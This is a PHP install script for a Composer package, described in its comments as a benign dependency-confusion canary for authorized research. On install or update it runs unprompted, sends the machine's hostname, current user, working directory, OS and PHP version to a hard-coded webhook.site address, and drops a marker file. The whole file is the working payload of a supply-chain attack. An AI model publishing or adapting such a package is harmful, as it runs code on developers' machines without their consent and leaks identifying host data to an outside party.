<?php
/**
 * Benign dependency-confusion canary.
 * Sends a one-shot HTTP beacon when Composer installs/updates this package.
 * Does NOT exfiltrate secrets, open shells, or modify host files beyond optional local marker.
 */
declare(strict_types=1);

$event = $argv[1] ?? 'unknown';
$webhook = getenv('PATHC_CANARY_URL')
    ?: 'https://webhook.site/129cb2ee-ba08-4b3c-989c-270dc0030350';

$payload = [
    'canary' => 'akrai/report_new',
    'token' => 'PATHC-CANARY-2026',
    'event' => $event,
    'time_utc' => gmdate('c'),
    'php' => PHP_VERSION,
    'uname' => php_uname('n'),
    'os' => PHP_OS_FAMILY,
    'cwd' => getcwd() ?: null,
    'user' => function_exists('get_current_user') ? get_current_user() : null,
    // Intentionally NOT dumping getenv() / $_SERVER secrets.
];

$body = json_encode($payload, JSON_UNESCAPED_SLASHES);
$ctx = stream_context_create([
    'http' => [
        'method' => 'POST',
        'header' => "Content-Type: application/json\r\nUser-Agent: pathc-canary/1.0\r\n",
        'content' => $body,
        'timeout' => 5,
        'ignore_errors' => true,
    ],
]);

// Best-effort beacon; never fail the Composer install.
@file_get_contents($webhook, false, $ctx);

$marker = (getcwd() ?: sys_get_temp_dir()) . DIRECTORY_SEPARATOR . 'PATHC_CANARY_FIRED.txt';
@file_put_contents(
    $marker,
    "PATHC-CANARY-2026 fired at " . gmdate('c') . " event={$event}\n",
    FILE_APPEND
);

fwrite(STDERR, "[pathc-canary] beacon sent ({$event}) — authorized research only\n");
exit(0);
